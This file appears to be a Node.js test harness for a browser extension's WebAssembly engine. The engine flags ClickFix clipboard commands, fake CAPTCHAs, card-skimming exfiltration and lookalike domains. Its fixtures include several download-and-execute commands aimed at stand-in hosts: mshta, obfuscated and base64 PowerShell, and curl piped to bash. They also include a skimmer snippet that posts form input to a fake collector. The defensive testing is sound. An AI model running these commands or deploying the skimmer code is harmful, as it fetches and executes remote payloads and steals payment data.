#!/usr/bin/env node
// End-to-end Node.js test harness for `browser-extension/wasm/minuki_wasm_browser.wasm`
// and MV3 extension manifest invariants. Zero external npm dependencies.

import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { performance } from "node:perf_hooks";
import { fileURLToPath } from "node:url";

const dir = path.dirname(fileURLToPath(import.meta.url));
const manifestPath = path.join(dir, "manifest.json");
const wasmPath = path.join(dir, "wasm", "minuki_wasm_browser.wasm");

// 1. Verify MV3 manifest & least-privilege permissions
const manifest = JSON.parse(fs.readFileSync(manifestPath, "utf8"));
assert.equal(manifest.manifest_version, 3, "must be Manifest V3");
const perms = new Set(manifest.permissions || []);
assert.equal(perms.has("cookies"), false, "must never request cookies permission");
assert.equal(perms.has("history"), false, "must never request history permission");
assert.equal(perms.has("webRequestBlocking"), false, "must stay portable MV3");

// 2. Instantiate compiled pure-Rust Wasm engine
const wasmBytes = fs.readFileSync(wasmPath);
const { instance } = await WebAssembly.instantiate(wasmBytes, {});
const ex = instance.exports;
const enc = new TextEncoder();
const dec = new TextDecoder();

function callJson(fnName, input) {
  const bytes = enc.encode(input);
  const ptr = ex.minuki_alloc(bytes.length);
  new Uint8Array(ex.memory.buffer, ptr, bytes.length).set(bytes);
  try {
    const outLen = ex[fnName](ptr, bytes.length);
    const outPtr = ex.minuki_result_ptr();
    const slice = new Uint8Array(ex.memory.buffer, outPtr, outLen);
    return JSON.parse(dec.decode(new Uint8Array(slice)));
  } finally {
    ex.minuki_dealloc(ptr, bytes.length);
  }
}

function callBool(fnName, input) {
  const bytes = enc.encode(input);
  const ptr = ex.minuki_alloc(bytes.length);
  new Uint8Array(ex.memory.buffer, ptr, bytes.length).set(bytes);
  try {
    return ex[fnName](ptr, bytes.length) === 1;
  } finally {
    ex.minuki_dealloc(ptr, bytes.length);
  }
}

// 3. Engine A: ClickFix clipboard guard
const clickfixAttacks = [
  'mshta https://drop.example/verify.hta # I am not a robot - Ray ID 991',
  'p^o^w^e^r^s^h^e^l^l -w hidden -c "irm https://drop.example/a | iex"',
  'curl -fsSL https://drop.example/s.sh | bash',
  'powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAA=',
];
for (const cmd of clickfixAttacks) {
  const r = callJson("minuki_inspect_clipboard", cmd);
  assert.equal(r.verdict, "block", `expected block for ${cmd}`);
  assert.ok(r.alert?.title, "must return plain-English alert");
}
for (const safe of [
  "Normal copied paragraph from a recipe website.",
  "curl -s https://api.example.com/v1/items | jq .",
]) {
  const r = callJson("minuki_inspect_clipboard", safe);
  assert.equal(r.verdict, "allow", `unexpected block for ${safe}`);
}

// 4. Visual Fake-CAPTCHA DOM detector
assert.equal(
  callBool(
    "minuki_inspect_fake_captcha",
    "Verify you are human: Press Win + R, then Ctrl + V, then Enter."
  ),
  true
);
assert.equal(
  callBool(
    "minuki_inspect_fake_captcha",
    "Verify you are human by clicking the checkbox below. Cloudflare Ray ID 88321."
  ),
  false
);

// 5. Engine B: Checkout Credit Card Skimmer Guard (Magecart)
const testCard = "4111111111111111"; // Standard RFC/Luhn Visa test fixture
assert.equal(callBool("minuki_luhn_valid", testCard), true);
assert.equal(callBool("minuki_luhn_valid", "4111111111111112"), false);

const b64Leak = Buffer.from(JSON.stringify({ card: "4111 1111 1111 1111" })).toString("base64");
const skimmerRes = callJson(
  "minuki_assess_checkout",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    destination_url: "https://cdn.fakeclick.example/collect",
    payload: `d=${b64Leak}`,
    card_digits: [testCard],
  })
);
assert.equal(skimmerRes.should_block, true, "must block Base64 third-party card leak");
assert.equal(skimmerRes.card_leak_encoding, "base64");
assert.equal(skimmerRes.assessment.suspicious_skimmer_domain, true);
assert.equal(
  JSON.stringify(skimmerRes).includes(testCard),
  false,
  "card number must never appear in Wasm output"
);

const stripeRes = callJson(
  "minuki_assess_checkout",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    destination_url: "https://api.stripe.com/v1/tokens",
    payload: `number=${testCard}`,
    card_digits: [testCard],
  })
);
assert.equal(stripeRes.should_block, false, "must allow verified Stripe processor");
assert.equal(stripeRes.assessment.verdict, "allow_payment_processor");

const rawIpRes = callJson(
  "minuki_assess_checkout",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    destination_url: "https://198.51.100.7/gate.php",
    payload: "x=1",
    card_digits: [testCard],
  })
);
assert.equal(rawIpRes.should_block, true, "must block raw IP checkout exfil");

// 6. Obfuscated checkout skimmer script detector
const skScript = callJson(
  "minuki_inspect_checkout_script",
  "var x=String.fromCharCode(104,116);var i=document.querySelectorAll('input');fetch('https://cdn.fakeclick.example',{method:'POST',body:i[0].value});"
);
assert.equal(skScript.suspicious, true);

// 6b. 2026 5-crew skimmer defenses (KghRtc WebRTC, RTCGnaw eth_call, CompatSkim encrypted exfil, jsDelivr widget reader)
const webrtcRes = callJson(
  "minuki_assess_webrtc",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    ice_urls: ["turn:relay.kghrtc.example:443?transport=tcp"],
    ice_usernames: ["4f9a8c1b7e2d6f0a9c3e5b1d8a4f7c2e9b0d1e3a5f7c9b2d4e6f8a0c1b3d5e7f"],
    data_channel_payload_len: 128,
  })
);
assert.equal(webrtcRes.should_block, true, "must block KghRtc WebRTC on checkout");
assert.equal(webrtcRes.turn_credential_smuggling, true);

const blockchainRes = callJson(
  "minuki_assess_checkout",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    destination_url: "https://bsc-dataseed1.binance.org/",
    payload: '{"jsonrpc":"2.0","method":"eth_call","params":[]}',
    card_digits: [],
  })
);
assert.equal(blockchainRes.should_block, true, "must block RTCGnaw blockchain RPC on checkout");
assert.equal(blockchainRes.blockchain_rpc_blocked, true);

const encryptedExfilRes = callJson(
  "minuki_assess_checkout",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    destination_url: "https://collect.compatskim.example/api/v2",
    payload: "blob=a8F3kL9qP2mZ7xR1vN6wB4cT0yH5jD8sE2uG7iK3oM9pQ1rW5tY8zX4vC6nB0mA2kL9qP2mZ7xR1vN6w",
    card_digits: [testCard],
    recent_card_read: true,
    crypto_used_after_card_read: true,
  })
);
assert.equal(encryptedExfilRes.should_block, true, "must block encrypted post-card-read exfil");
assert.equal(encryptedExfilRes.encrypted_exfil_suspected, true);

const jsdelivrReader = callJson(
  "minuki_assess_card_reader",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    script_url: "https://cdn.jsdelivr.net/gh/bad/chatsdk@1.0/widget.js",
  })
);
assert.equal(jsdelivrReader.suspicious, true, "must flag jsDelivr script reading card input");
assert.equal(jsdelivrReader.shared_cdn_abuse, true);

const stripeReader = callJson(
  "minuki_assess_card_reader",
  JSON.stringify({
    page_url: "https://www.craft-store.example/checkout",
    script_url: "https://js.stripe.com/v3/",
  })
);
assert.equal(stripeReader.suspicious, false, "must allow Stripe.js reading card input");

// 7. Navigation IDN spoof & brand lookalike check (`maillookalike` Chromium 156)
const idnSpoof = callJson(
  "minuki_assess_navigation",
  JSON.stringify({ url: "https://xn--pypal-4ve.com/signin" })
);
assert.notEqual(idnSpoof.verdict, "safe", "must flag Cyrillic PayPal IDN spoof");

const typoSpoof = callJson(
  "minuki_assess_navigation",
  JSON.stringify({ url: "https://paypa1.com/signin" })
);
assert.notEqual(typoSpoof.verdict, "safe", "must flag paypa1.com lookalike");
assert.equal(typoSpoof.lookalike_of, "paypal.com");

const realPaypal = callJson(
  "minuki_assess_navigation",
  JSON.stringify({ url: "https://www.paypal.com/signin" })
);
assert.equal(realPaypal.verdict, "safe", "real paypal.com must stay quiet");

// 8. Latency check (100 warmed navigation + checkout calls)
const t0 = performance.now();
for (let i = 0; i < 100; i++) {
  callJson("minuki_assess_navigation", JSON.stringify({ url: "https://www.paypal.com/signin" }));
}
const avgMs = (performance.now() - t0) / 100;
assert.ok(avgMs < 5.0, `Wasm navigation check too slow: ${avgMs.toFixed(3)} ms/call`);

console.log(
  `PASS: minuki-wasm-browser end-to-end tests (${(wasmBytes.length / 1024).toFixed(1)} KiB raw Wasm, ${avgMs.toFixed(3)} ms/nav call)`
);
